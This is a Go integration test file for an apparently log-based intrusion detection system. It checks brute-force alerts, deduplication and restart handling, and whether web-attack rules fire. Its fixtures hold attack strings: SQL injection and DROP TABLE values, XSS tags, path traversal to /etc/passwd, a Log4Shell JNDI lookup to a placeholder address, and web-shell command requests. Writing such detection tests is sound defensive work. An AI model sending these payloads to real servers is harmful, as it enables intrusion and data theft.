//go:build integration

package detect

import (
	"context"
	"database/sql"
	"encoding/json/v2"
	"fmt"
	"log/slog"
	"math/rand/v2"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"sentrix/internal/config"
	"sentrix/internal/schema"
	"sentrix/internal/store"
	"sentrix/internal/store/clickhouse"
	"sentrix/internal/store/postgres"
	"sentrix/internal/testenv"
)

const bruteForceID = "6f1c7f0e-6a55-4d0c-9d0f-0a8f5c1b7e21"

var everyStatus = []postgres.Status{postgres.StatusNew, postgres.StatusInvestigating, postgres.StatusClosed, postgres.StatusSuppressed}

type env struct {
	t        *testing.T
	cfg      config.Server
	db       *sql.DB
	events   *clickhouse.Events
	store    *postgres.Detections
	detector *Detector
}

// newEnv returns empty databases with the given rules, which look at events that
// were stored in the last three hours.
func newEnv(t *testing.T, rules ...string) *env {
	t.Helper()
	cfg := testenv.Databases(t)
	log := slog.New(slog.DiscardHandler)
	if _, err := store.Migrate(t.Context(), cfg, log); err != nil {
		t.Fatal(err)
	}
	events, err := clickhouse.OpenEvents(cfg.ClickHouse)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { events.Close() })
	// Otherwise ClickHouse might remove duplicates before a query sees them.
	ch := clickhouse.OpenDB(cfg.ClickHouse)
	defer ch.Close()
	if _, err := ch.ExecContext(t.Context(), "SYSTEM STOP MERGES events"); err != nil {
		t.Fatal(err)
	}
	db, err := postgres.OpenDB(cfg.Postgres.DSN)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { db.Close() })
	e := &env{t: t, cfg: cfg, db: db, events: events, store: postgres.NewDetections(db, "slack", "webhook")}
	e.detector = New(events, e.store, log)
	e.importRules(rules...)
	e.exec(`UPDATE rule_state SET checkpoint = now() - interval '3 hours'`)
	return e
}

// rules returns the rules without the health checks, which aren't the detector's.
func (e *env) rules() []postgres.Rule {
	e.t.Helper()
	all, err := e.store.Rules(e.t.Context())
	if err != nil {
		e.t.Fatal(err)
	}
	return slices.DeleteFunc(all, func(r postgres.Rule) bool {
		if r.Format == postgres.FormatHealth && !r.LastRunAt.IsZero() {
			e.t.Errorf("the detector ran the health check %q", r.Title)
		}
		return r.Format == postgres.FormatHealth
	})
}

func (e *env) importRules(sources ...string) {
	e.t.Helper()
	var rules []postgres.Rule
	for _, source := range sources {
		r, err := Parse([]byte(source))
		if err != nil {
			e.t.Fatal(err)
		}
		rules = append(rules, postgres.Rule{ID: r.ID, Format: r.Format, Title: r.Title, Level: r.Level, Source: source})
	}
	if _, err := e.store.ImportRules(e.t.Context(), rules); err != nil {
		e.t.Fatal(err)
	}
}

func (e *env) exec(query string) {
	e.t.Helper()
	if _, err := e.db.ExecContext(e.t.Context(), query); err != nil {
		e.t.Fatal(err)
	}
}

func (e *env) insert(events ...schema.Event) {
	e.t.Helper()
	if err := e.events.Insert(e.t.Context(), events); err != nil {
		e.t.Fatal(err)
	}
}

// found is an alert as "level group: n events".
func (e *env) alerts() (found []string) {
	e.t.Helper()
	all, err := e.store.Alerts(e.t.Context(), 1000, everyStatus...)
	if err != nil {
		e.t.Fatal(err)
	}
	for _, a := range all {
		evidence, err := e.store.Evidence(e.t.Context(), a.ID)
		if err != nil {
			e.t.Fatal(err)
		}
		group := ""
		for _, g := range a.Group {
			group += " " + g.Field + "=" + g.Value
		}
		found = append(found, fmt.Sprintf("%s%s: %d events", a.Level, group, len(evidence)))
	}
	slices.Sort(found)
	return found
}

// want runs the detector and compares the alerts.
func (e *env) want(what string, alerts ...string) {
	e.t.Helper()
	for i := range 2 { // a second run must change nothing
		e.detector.round(e.t.Context())
		if got := e.alerts(); !slices.Equal(got, alerts) {
			e.t.Errorf("%s, run %d: alerts %q, want %q", what, i+1, got, alerts)
		}
	}
	rules := e.rules()
	for _, r := range rules {
		if r.LastError != "" {
			e.t.Errorf("%s: rule %s failed: %s", what, r.Title, r.LastError)
		}
	}
}

func bruteForceRule(t *testing.T) string {
	t.Helper()
	data, err := os.ReadFile("../../rules/native/ssh_brute_force_success.yml")
	if err != nil {
		t.Fatal(err)
	}
	return string(data)
}

func login(id, ip string, at time.Time, outcome string) schema.Event {
	addr := schema.StoredIP(netip.MustParseAddr(ip))
	return schema.Event{
		EventID: id, Timestamp: at.UTC().Truncate(time.Millisecond), CollectedAt: at, ReceivedAt: at, IngestedAt: time.Now().UTC(),
		HostName: "web01", SourceType: "linux.auth", ParseStatus: schema.ParseOK, EventCategory: "authentication", EventAction: "ssh_login",
		EventOutcome: outcome, EventCount: 1, SourceIP: &addr, UserName: "alice", Attributes: map[string]string{},
	}
}

// attack returns failures 10 seconds apart and then a success.
func attack(ip string, start time.Time, failures int) []schema.Event {
	var events []schema.Event
	for i := range failures {
		events = append(events, login(fmt.Sprintf("%s-f%d", ip, i), ip, start.Add(time.Duration(i)*10*time.Second), "failure"))
	}
	return append(events, login(ip+"-s", ip, start.Add(time.Duration(failures)*10*time.Second), "success"))
}

func TestReferenceScenario(t *testing.T) {
	t.Parallel()
	e := newEnv(t, starterRules(t)...)
	start := time.Now().Add(-5 * time.Minute)
	e.insert(attack("203.0.113.9", start, 20)...)
	e.want("20 failures, then success", "high host.name=web01 source.ip=203.0.113.9: 21 events")

	all, err := e.store.Alerts(t.Context(), 10, everyStatus...)
	if err != nil {
		t.Fatal(err)
	}
	a := all[0]
	if a.RuleID != bruteForceID || a.EvidenceTruncated || a.FirstEventAt.Sub(start).Abs() > time.Millisecond || a.LastEventAt.Sub(a.FirstEventAt) != 200*time.Second {
		t.Errorf("alert: %+v", a)
	}
}

func TestNoAlertWithoutTheWholeSequence(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	start := time.Now().Add(-10 * time.Minute)
	e.insert(attack("203.0.113.1", start, 19)...)
	before := attack("203.0.113.2", start, 25)
	before[25].Timestamp = start.Add(-time.Second).UTC()
	e.insert(before...)
	for i := range 20 {
		e.insert(login(fmt.Sprint("many", i), fmt.Sprintf("198.51.100.%d", i), start, "failure"))
	}
	e.insert(login("many-s", "198.51.100.1", start.Add(time.Minute), "success"))
	e.want("19 failures, success first, different addresses")
}

func TestDuplicatesDontCount(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	start := time.Now().Add(-5 * time.Minute)
	for range 3 {
		e.insert(attack("203.0.113.1", start, 19)...)
		e.insert(attack("203.0.113.2", start, 20)...)
	}
	e.want("everything delivered three times", "high host.name=web01 source.ip=203.0.113.2: 21 events")

	// Copies that arrive later count as new for ClickHouse. One of them has another
	// time, because the log's own time was refused and replaced.
	again := attack("203.0.113.2", start, 20)
	again[20].Timestamp = again[20].Timestamp.Add(time.Second)
	e.insert(again...)
	e.want("delivered again after the alert", "high host.name=web01 source.ip=203.0.113.2: 21 events")
}

// The same event with a very different time is still the same event.
func TestCopyWithAnotherTimeIsNoSecondAlert(t *testing.T) {
	t.Parallel()
	e := newEnv(t, "id: 11111111-2222-4333-8444-555555555555\ntitle: T\nlevel: low\ntype: threshold\ngroup_by: [source.ip]\nwindow: 1m\nmin_count: 1\nwhere: { event.outcome: failure }\n")
	ev := login("same", "203.0.113.9", time.Now().Add(-time.Hour), "failure")
	e.insert(ev)
	e.want("the first copy", "low source.ip=203.0.113.9: 1 events")
	ev.Timestamp, ev.IngestedAt = time.Now().UTC(), time.Now().UTC()
	e.insert(ev)
	e.want("the second copy", "low source.ip=203.0.113.9: 1 events")
}

func TestRepeatedMessagesCount(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	for i, n := range []uint32{18, 19} {
		events := attack(fmt.Sprintf("203.0.113.%d", i), time.Now().Add(-time.Minute), 2)
		events[0].EventCount = n
		e.insert(events...)
	}
	e.want("18+1 and 19+1 failures", "high host.name=web01 source.ip=203.0.113.1: 3 events")
}

// A rule can count different values instead of events. An event without a value counts
// for nothing, and a value that is there twice only once.
func TestDifferentValuesCount(t *testing.T) {
	t.Parallel()
	e := newEnv(t, "id: 11111111-2222-4333-8444-555555555555\ntitle: T\nlevel: low\ntype: threshold\ngroup_by: [source.ip]\nwindow: 1m\n"+
		"distinct: attributes.port\nmin_count: 3\nwhere: { event.outcome: failure }\n")
	try := func(ip string, ports ...string) {
		for i, port := range ports {
			ev := login(fmt.Sprintf("%s-%d", ip, i), ip, time.Now().Add(-time.Minute+time.Duration(i)*time.Second), "failure")
			ev.EventCount = 5
			if port != "" {
				ev.Attributes["port"] = port
			}
			e.insert(ev)
		}
	}
	try("203.0.113.1", "a", "b", "a", "b", "", "")
	try("203.0.113.2", "a", "b", "a", "", "' OR 1=1")
	e.want("two and three different ports", "low source.ip=203.0.113.2: 4 events")
}

// An event gets its ingested_at before the insert, which can take a while. By then
// the detector has already searched that time.
func TestSlowInsertsAreFound(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	e.want("nothing yet")
	events := attack("203.0.113.9", time.Now().Add(-5*time.Minute), 20)
	for i := range events {
		events[i].IngestedAt = time.Now().Add(-90 * time.Second).UTC()
	}
	e.insert(events...)
	e.want("stored behind the checkpoint", "high host.name=web01 source.ip=203.0.113.9: 21 events")
}

func TestLateEvents(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	start := time.Now().Add(-15 * time.Minute)
	early := func(events []schema.Event, ingested time.Time) []schema.Event {
		for i := range events {
			events[i].IngestedAt = ingested.UTC()
		}
		return events
	}
	// The success arrives in time. The failures come 10 minutes later.
	first := attack("203.0.113.1", start, 20)
	e.insert(early(first[20:], first[20].Timestamp)...)
	// Everything but the last failure arrives in time.
	second := attack("203.0.113.2", start, 20)
	e.insert(early(slices.Delete(slices.Clone(second), 19, 20), second[20].Timestamp)...)
	e.want("before the late events")

	e.insert(first[:20]...)
	e.insert(second[19])
	e.insert(attack("203.0.113.3", start, 20)...)
	e.want("after them",
		"high host.name=web01 source.ip=203.0.113.1: 21 events",
		"high host.name=web01 source.ip=203.0.113.2: 21 events",
		"high host.name=web01 source.ip=203.0.113.3: 21 events")
	if delay := time.Since(first[20].Timestamp); delay < 10*time.Minute {
		t.Errorf("the events were only %s late", delay)
	}
}

// The detector is stopped at random moments while it works through three hours of
// attacks, and its transactions fail at random. Every attack must still become one
// alert with all its events.
func TestRestartsLoseAndRepeatNothing(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	seed := uint64(time.Now().UnixNano())
	t.Logf("seed %d", seed)
	rnd := rand.New(rand.NewPCG(seed, 0))
	const attacks = 150
	var events []schema.Event
	var want []string
	for i := range attacks {
		ip := fmt.Sprintf("203.0.113.%d", i)
		at := time.Now().Add(-time.Duration(5+rnd.IntN(170)) * time.Minute)
		for _, ev := range attack(ip, at, 20) {
			ev.IngestedAt = ev.Timestamp.Add(time.Duration(rnd.IntN(3000)) * time.Millisecond)
			events = append(events, ev)
		}
		want = append(want, "high host.name=web01 source.ip="+ip+": 21 events")
	}
	slices.Sort(want)
	e.insert(events...)
	// The error comes after the alerts are inserted and before the commit.
	e.exec(`CREATE FUNCTION fail() RETURNS trigger LANGUAGE plpgsql AS $$
		BEGIN IF NEW.last_error = '' AND random() < 0.4 THEN RAISE EXCEPTION 'test failure'; END IF; RETURN NEW; END $$`)
	e.exec(`CREATE TRIGGER fail BEFORE UPDATE ON rule_state FOR EACH ROW EXECUTE FUNCTION fail()`)

	checkpoint := func() time.Time {
		rules := e.rules()
		return rules[0].Checkpoint
	}
	start, stops, partial := time.Now(), 0, 0
	for deadline := start.Add(2 * time.Minute); checkpoint().Before(start); stops++ {
		if time.Now().After(deadline) {
			t.Fatalf("not done after %d restarts, checkpoint %s", stops, checkpoint())
		}
		var n int
		if err := e.db.QueryRowContext(t.Context(), `SELECT count(*) FROM alerts`).Scan(&n); err != nil {
			t.Fatal(err)
		}
		if n > 0 && n < attacks {
			partial++
		}
		// The time grows, so that a slow computer gets through a step too.
		ctx, cancel := context.WithTimeout(t.Context(), time.Duration(rnd.IntN(80+stops))*time.Millisecond)
		New(e.events, e.store, slog.New(slog.DiscardHandler)).round(ctx)
		cancel()
	}
	t.Logf("%d restarts, %d of them with some alerts stored", stops, partial)
	if partial < 3 {
		t.Error("the detector was hardly ever stopped in the middle")
	}
	if got := e.alerts(); !slices.Equal(got, want) {
		t.Errorf("%d alerts, want %d: %q", len(got), len(want), got)
	}
}

func TestDetectorsAtTheSameTimeDontRepeatAlerts(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	var want []string
	for round := range 5 {
		for i := range 20 {
			ip := fmt.Sprintf("203.0.113.%d", round*20+i)
			e.insert(attack(ip, time.Now().Add(-5*time.Minute), 20)...)
			want = append(want, "high host.name=web01 source.ip="+ip+": 21 events")
		}
		// So near that one step finds everything, and all detectors take it at once.
		e.exec(`UPDATE rule_state SET checkpoint = now() - interval '1 minute'`)
		var wg sync.WaitGroup
		start := make(chan struct{})
		for range 6 {
			wg.Go(func() {
				<-start
				New(e.events, e.store, slog.New(slog.DiscardHandler)).round(t.Context())
			})
		}
		close(start)
		wg.Wait()
	}
	slices.Sort(want)
	if got := e.alerts(); !slices.Equal(got, want) {
		t.Errorf("%d alerts, want %d: %q", len(got), len(want), got)
	}
}

func TestRuleValuesAreData(t *testing.T) {
	t.Parallel()
	values := []string{`' OR 1=1 --`, `'; DROP TABLE events; --`, `\' OR 1=1 --`, `{p0:String}`, `%`, `" OR ""="`}
	rule := func(value string) string {
		return "id: 11111111-2222-4333-8444-555555555555\ntitle: T\nlevel: low\ntype: threshold\ngroup_by: [user.name]\nwindow: 1m\nmin_count: 1\n" +
			"where: { user.name: '" + strings.ReplaceAll(value, "'", "''") + "' }\n"
	}
	e := newEnv(t, rule("nobody"))
	for i, v := range append(values, "alice", "bob") {
		ev := login(fmt.Sprint(i), "203.0.113.9", time.Now(), "failure")
		ev.UserName = v
		e.insert(ev)
	}
	e.want("a rule for nobody")
	var want []string
	for _, v := range values {
		e.importRules(rule(v))
		e.exec(`UPDATE rule_state SET checkpoint = now() - interval '1 hour'`)
		want = append(want, "low user.name="+v+": 1 events")
		slices.Sort(want)
		e.want("a rule for "+v, want...)
	}
}

// An attacker chooses user names. None of them may stop a rule.
func TestHostileGroupValuesDontStopARule(t *testing.T) {
	t.Parallel()
	e := newEnv(t, "id: 11111111-2222-4333-8444-555555555555\ntitle: T\nlevel: low\ntype: threshold\ngroup_by: [user.name]\nwindow: 1m\nmin_count: 1\nwhere: { event.outcome: failure }\n")
	long := strings.Repeat("a", 200_000)
	names := []string{"\x00", "\xff", "\xff\xfe", "\xff\x00", long + "a", long + "b", "x\ny\x1b[2J", `{"a":1}`, `\u0000`, "é"}
	at := time.Now() // the same for all, so that names that look the same once stored could end up in one alert
	for i, name := range names {
		ev := login(fmt.Sprint(i), "203.0.113.9", at, "failure")
		ev.UserName = name
		e.insert(ev)
	}
	e.detector.round(t.Context())
	e.detector.round(t.Context())
	if got := e.alerts(); len(got) != len(names) {
		t.Errorf("%d alerts, want one for each of the %d names: %.300q", len(got), len(names), got)
	}
}

// An attack that goes on for an hour is searched in several steps. It is one alert
// with a limited number of events.
func TestLongAttackIsOneAlert(t *testing.T) {
	t.Parallel()
	e := newEnv(t, "id: 11111111-2222-4333-8444-555555555555\ntitle: T\nlevel: medium\ntype: threshold\ngroup_by: [source.ip]\nwindow: 5m\nmin_count: 50\nwhere: { event.outcome: failure }\n")
	start := time.Now().Add(-time.Hour)
	var events []schema.Event
	for i := range 3600 {
		ev := login(fmt.Sprint(i), "203.0.113.9", start.Add(time.Duration(i)*time.Second), "failure")
		ev.IngestedAt = ev.Timestamp.Add(time.Second)
		events = append(events, ev)
	}
	e.insert(events...)
	e.want("an hour of failures", "medium source.ip=203.0.113.9: 1000 events")
	all, err := e.store.Alerts(t.Context(), 10, everyStatus...)
	if err != nil {
		t.Fatal(err)
	}
	if a := all[0]; !a.EvidenceTruncated || a.LastEventAt.Sub(a.FirstEventAt).Round(time.Second) != 3599*time.Second {
		t.Errorf("alert: %+v", a)
	}
}

func TestRuleState(t *testing.T) {
	t.Parallel()
	e := newEnv(t)
	ctx := t.Context()
	old := time.Now().Add(-10 * time.Minute)
	stored := func(ip string, ingested time.Time) {
		events := attack(ip, old, 20)
		for i := range events {
			events[i].IngestedAt = ingested.UTC()
		}
		e.insert(events...)
	}
	one, two := "high host.name=web01 source.ip=203.0.113.1: 21 events", "high host.name=web01 source.ip=203.0.113.2: 21 events"

	stored("203.0.113.9", old)
	e.importRules(bruteForceRule(t))
	e.want("a new rule and an old attack")
	stored("203.0.113.1", time.Now())
	e.want("an attack after the import", one)

	if err := e.store.SetRuleEnabled(ctx, bruteForceID, false); err != nil {
		t.Fatal(err)
	}
	e.exec(`UPDATE rule_state SET checkpoint = now() - interval '1 hour'`)
	stored("203.0.113.8", old)
	e.want("while the rule is off", one)
	if err := e.store.SetRuleEnabled(ctx, bruteForceID, true); err != nil {
		t.Fatal(err)
	}
	e.want("after it was off", one)

	// The clock was wrong and is set back.
	e.exec(`UPDATE rule_state SET checkpoint = now() + interval '1 day'`)
	stored("203.0.113.2", time.Now())
	e.want("a checkpoint in the future", one, two)
	rules := e.rules()
	if d := time.Since(rules[0].Checkpoint); d < 0 || d > time.Minute {
		t.Errorf("the checkpoint is %s old", d)
	}
}

// A rule that can't run says so and doesn't hold up the others.
func TestBrokenRuleDoesntStopOthers(t *testing.T) {
	t.Parallel()
	e := newEnv(t, bruteForceRule(t))
	e.exec(`INSERT INTO rules (rule_id, format, title, level, source) VALUES ('11111111-2222-4333-8444-555555555555', 'sigma', 'A', 'low', 'x: y')`)
	e.exec(`INSERT INTO rule_state (rule_id, checkpoint) VALUES ('11111111-2222-4333-8444-555555555555', now() - interval '1 hour')`)
	e.insert(attack("203.0.113.9", time.Now().Add(-5*time.Minute), 20)...)
	e.detector.round(t.Context())
	if got := e.alerts(); len(got) != 1 {
		t.Errorf("alerts %q, want one", got)
	}
	rules := e.rules()
	if broken := rules[0]; !strings.Contains(broken.LastError, "can't be used") || time.Since(broken.Checkpoint) < time.Hour {
		t.Errorf("state of the broken rule: %+v", broken)
	}
}

func starterRules(t *testing.T) (sources []string) {
	t.Helper()
	for _, path := range starterFiles(t) {
		data, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		sources = append(sources, string(data))
	}
	return sources
}

func starterFiles(t *testing.T) []string {
	t.Helper()
	files, err := filepath.Glob("../../rules/*/*.yml")
	if err != nil || len(files) != 99 {
		t.Fatalf("found %d starter rules, want 99: %v", len(files), err)
	}
	return files
}

// Each starter rule has a sample in which every event belongs to one alert, and
// one that comes close without an alert.
func TestStarterRules(t *testing.T) {
	t.Parallel()
	cfg := newEnv(t).cfg.ClickHouse
	for _, path := range starterFiles(t) {
		name := strings.TrimSuffix(filepath.Base(path), ".yml")
		t.Run(name, func(t *testing.T) {
			source, err := os.ReadFile(path)
			if err != nil {
				t.Fatal(err)
			}
			rule, err := Parse(source)
			if err != nil {
				t.Fatal(err)
			}
			try := func(kind string) (int, []Match) {
				t.Helper()
				f, err := os.Open(filepath.Join("../../test/testdata/rules", name+"."+kind+".ndjson"))
				if err != nil {
					t.Fatal(err)
				}
				defer f.Close()
				sample, err := ReadSample(f)
				if err != nil {
					t.Fatal(err)
				}
				matches, err := Test(t.Context(), cfg, rule, sample)
				if err != nil {
					t.Fatal(err)
				}
				return len(sample), matches
			}
			if n, matches := try("match"); len(matches) != 1 || len(matches[0].Evidence) != n {
				t.Errorf("matching sample: %d matches, want one with all %d events: %+v", len(matches), n, matches)
			}
			if _, matches := try("other"); len(matches) != 0 {
				t.Errorf("other sample: %+v", matches)
			}
		})
	}
}

// Requests that somebody invented, as a web server would log them. The rules for single
// requests have to find these attacks, whatever web server it is, and nothing in the
// harmless ones. What they miss is here too, so that a change shows.
func TestWebRequests(t *testing.T) {
	t.Parallel()
	cfg := newEnv(t).cfg.ClickHouse
	found := []string{
		"/p?id=1%20UNION%20SELECT%201,2", "/p?id=1%20%55NION%20%53ELECT%201,2", "/p?id=1%20UNION/*x*/SELECT%201,2", "/p?id=1%20UNION%0ASELECT%201,2",
		"/p?id=1%2520UNION%2520SELECT%25201,2", "/p/1%20UNION%20SELECT%201,2", "/p?id=1%27%20OR%20%271%27=%271", "/p?id=1%27+AND+SLEEP(5)--+", "/p?id=1+AND+1=1",
		"/p?q=%3Cscript%3Ealert(1)%3C/script%3E", "/p?q=%253Cscript%253Ealert(1)%253C/script%253E", "/p?q=%3Cimg%20src=x%20onerror=alert(1)%3E",
		"/x?f=..%2f..%2f..%2fetc%2fpasswd", "/x?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh",
		"/x?n=%7B%7B7*7%7D%7D", "/x?n=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.7%2Fa%7D", "/x?n=%24%7B%24%7Blower%3Aj%7Dndi%3Aldap%3A%2F%2Fx%7D",
		"/up/shell.php?cmd=whoami", "/up/shell.php?cmd=cat%20/etc/passwd", "/.git/config",
	}
	missed := []string{
		"/p?id=(SELECT+password+FROM+users)", "/p?id=1+OR+2>1", "/x?f=....//....//app.ini", "/up/shell.php?cmd=ls", "/up/shell.php?c=d2hvYW1p",
	}
	harmless := []string{
		"/search?q=credit+union+selection", "/search?q=select+a+union+rep", "/docs/sql/select", "/blog/how-to-script-in-bash", "/p?redirect=%2Fhome%2Falice",
		"/a?b=1%2B1%3D2", "/img/..%20dots.png", "/forum?text=I%20like%20%3C3%20scripts", "/api?filter=name%20or%20id", "/q?s=O%27Brien",
		"/?utm_campaign=%7B%7Bcampaign.name%7D%7D", "/shop/repo.git/info/refs", "/list?order=price&sort=id",
	}
	files, err := filepath.Glob("../../rules/sigma*/web_*.yml")
	if err != nil || len(files) < 15 {
		t.Fatal(files, err)
	}
	var rules []Rule
	for _, path := range files {
		source, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		rule, err := Parse(source)
		if err != nil {
			t.Fatal(err)
		}
		rules = append(rules, rule)
	}
	requests := slices.Concat(found, missed, harmless)
	for source, line := range map[string]string{
		"nginx.access":  `203.0.113.9 - - [01/Jan/2027:10:00:00 +0000] "GET %s HTTP/1.1" 200 512 "-" "x"`,
		"apache.access": `shop.example:443 203.0.113.9 - - [01/Jan/2027:10:00:00 +0000] "GET %s HTTP/1.1" 200 512 "-" "x"`,
		"caddy.access":  `{"ts":1798797600,"logger":"http.log.access","request":{"remote_ip":"203.0.113.9","method":"GET","uri":"%s"},"status":200}`,
	} {
		var sample strings.Builder
		for _, request := range requests {
			raw, err := json.Marshal(fmt.Sprintf(line, request))
			if err != nil {
				t.Fatal(err)
			}
			fmt.Fprintf(&sample, `{"source_type": %q, "host.name": "h", "raw": %s}`+"\n", source, raw)
		}
		events, err := ReadSample(strings.NewReader(sample.String()))
		if err != nil {
			t.Fatal(err)
		}
		by := map[string][]string{} // titles of the rules by request
		for _, rule := range rules {
			matches, err := Test(t.Context(), cfg, rule, events)
			if err != nil {
				t.Fatal(err)
			}
			for _, m := range matches {
				for _, e := range m.Evidence {
					var n int
					if _, err := fmt.Sscanf(e.EventID, "line-%d", &n); err != nil {
						t.Fatal(err)
					}
					by[requests[n-1]] = append(by[requests[n-1]], rule.Title)
				}
			}
		}
		for i, request := range requests {
			if rules, want := by[request], i < len(found); (rules != nil) != want {
				t.Errorf("%s: %s found by %q, want found = %v", source, request, rules, want)
			}
		}
	}
}

// The messages of sshd and sudo come from auth.log or from the journal. A rule for
// Linux has to find them in both, but nothing else in the journal, and nothing from
// other devices.
func TestLinuxLogSources(t *testing.T) {
	t.Parallel()
	cfg := newEnv(t).cfg.ClickHouse
	sample, err := ReadSample(strings.NewReader(`
{"source_type": "linux.auth", "host.name": "h", "user.name": "file", "raw": "2026-12-29T10:00:00Z h sshd[1]: Failed password for file from 203.0.113.9 port 1 ssh2"}
{"source_type": "linux.auth", "host.name": "h", "user.name": "file", "raw": "2026-12-29T10:00:01Z h sudo:    file : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls"}
{"source_type": "syslog", "host.name": "h", "user.name": "device", "raw": "<86>1 2026-12-29T10:00:02Z h sshd 1 - - Failed password for device from 203.0.113.9 port 1 ssh2"}
{"source_type": "journald", "host.name": "h", "user.name": "journal", "raw": "{\"_UID\":\"0\",\"_TRANSPORT\":\"syslog\",\"SYSLOG_FACILITY\":\"4\",\"SYSLOG_IDENTIFIER\":\"sshd-session\",\"__REALTIME_TIMESTAMP\":\"1798538405000000\",\"MESSAGE\":\"Failed password for journal from 203.0.113.9 port 1 ssh2\"}"}
{"source_type": "journald", "host.name": "h", "user.name": "journal", "raw": "{\"_UID\":\"0\",\"_TRANSPORT\":\"syslog\",\"SYSLOG_FACILITY\":\"10\",\"SYSLOG_IDENTIFIER\":\"sudo\",\"__REALTIME_TIMESTAMP\":\"1798538406000000\",\"MESSAGE\":\"   journal : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls\"}"}
{"source_type": "journald", "host.name": "h", "user.name": "kernel", "raw": "{\"_TRANSPORT\":\"kernel\",\"SYSLOG_FACILITY\":\"0\",\"SYSLOG_IDENTIFIER\":\"kernel\",\"__REALTIME_TIMESTAMP\":\"1798538407000000\",\"MESSAGE\":\"x\"}"}
{"source_type": "linux.audit", "host.name": "h", "user.name": "audit", "raw": "type=USER_AUTH msg=audit(1798538408.000:7): pid=1 uid=0 msg='op=PAM:authentication acct=\"audit\" exe=\"/usr/bin/sudo\" res=failed'"}
`))
	if err != nil {
		t.Fatal(err)
	}
	for service, want := range map[string]int{"auth": 4, "sshd": 2, "sudo": 2, "auditd": 1} {
		rule, err := Parse(fmt.Appendf(nil, "title: T\nid: 6f1c7f0e-6a55-4d0c-9d0f-0a8f5c1b7e21\nlevel: low\nlogsource: {product: linux, service: %s}\n"+
			"detection: {s: {host.name: h}, condition: s}\n", service))
		if err != nil {
			t.Fatal(err)
		}
		matches, err := Test(t.Context(), cfg, rule, sample)
		if err != nil {
			t.Fatal(err)
		}
		got := 0
		for _, m := range matches {
			got += len(m.Evidence)
		}
		if got != want {
			t.Errorf("service %s: %d events, want %d", service, got, want)
		}
	}
}
